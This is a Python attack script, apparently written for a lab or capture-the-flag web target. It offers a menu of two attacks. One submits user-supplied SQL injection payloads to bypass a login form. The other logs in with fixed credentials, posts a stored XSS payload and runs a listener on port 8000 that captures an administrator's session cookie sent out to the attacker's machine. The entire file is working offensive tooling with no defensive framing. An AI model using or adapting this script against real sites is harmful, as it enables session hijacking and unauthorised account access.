import requests
import urllib.parse
import re
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

target = "http://proxy"
cookie_received = None

# === Stealing Cookies via XSS Listener ===
class StealHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        global cookie_received
        parsed = urllib.parse.urlparse(self.path)
        query = urllib.parse.parse_qs(parsed.query)
        cookie = query.get('cookie', [''])[0]
        cookie_received = cookie
        print(f"\n[🍪] Stolen cookie: {cookie}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK")

def run_listener():
    print("[*] Listening for stolen cookies on http://0.0.0.0:8000/log?cookie=...")
    server = HTTPServer(("0.0.0.0", 8000), StealHandler)
    server.timeout = 120  # 2-minute timeout
    while cookie_received is None:
        server.handle_request()

# === SQL Injection Attack ===
def sqli_attack():
    print("\n[*] SQL Injection Mode")
    username = input("Enter SQLi payload for username: ")
    password = input("Enter SQLi payload for password: ")

    print("[*] Sending login request...")
    r = requests.post(f"{target}/index.php", data={
        "username": username,
        "password": password
    })

    if "Welcome" in r.text:
        match = re.search(r"Welcome, ([a-zA-Z0-9_]+)", r.text)
        user = match.group(1) if match else "unknown"
        print(f"[+] SQL Injection SUCCESS! Logged in as: {user}")
    else:
        print("[-] SQL Injection failed.")

# === XSS Attack ===
def xss_attack():
    global cookie_received
    cookie_received = None

    print("\n[*] XSS Attack Mode")
    payload = input("Enter XSS payload: ")

    print("[*] Logging in as alice...")
    session = requests.Session()
    session.post(f"{target}/index.php", data={"username": "alice", "password": "wonderland"})

    print("[*] Submitting XSS payload...")
    session.post(f"{target}/report.php", data={"report": payload})

    # Start listener thread
    listener_thread = threading.Thread(target=run_listener)
    listener_thread.start()

    print("[~] Waiting for admin to visit and trigger XSS...")
    listener_thread.join()

    if cookie_received:
        print(f"[✅] Admin cookie stolen: {cookie_received}")
    else:
        print("[⏰] Timeout — no cookie received.")

# === Main Menu ===
def menu():
    while True:
        print("\nWhat attack do you want to perform?")
        print("1. SQL Injection (bypass login)")
        print("2. XSS (steal admin cookie)")
        print("3. Quit")
        choice = input("Enter 1, 2 or 3: ").strip()

        if choice == "1":
            sqli_attack()
        elif choice == "2":
            xss_attack()
        elif choice == "3":
            print("Exiting.")
            break
        else:
            print("Invalid choice.")

if __name__ == "__main__":
    menu()
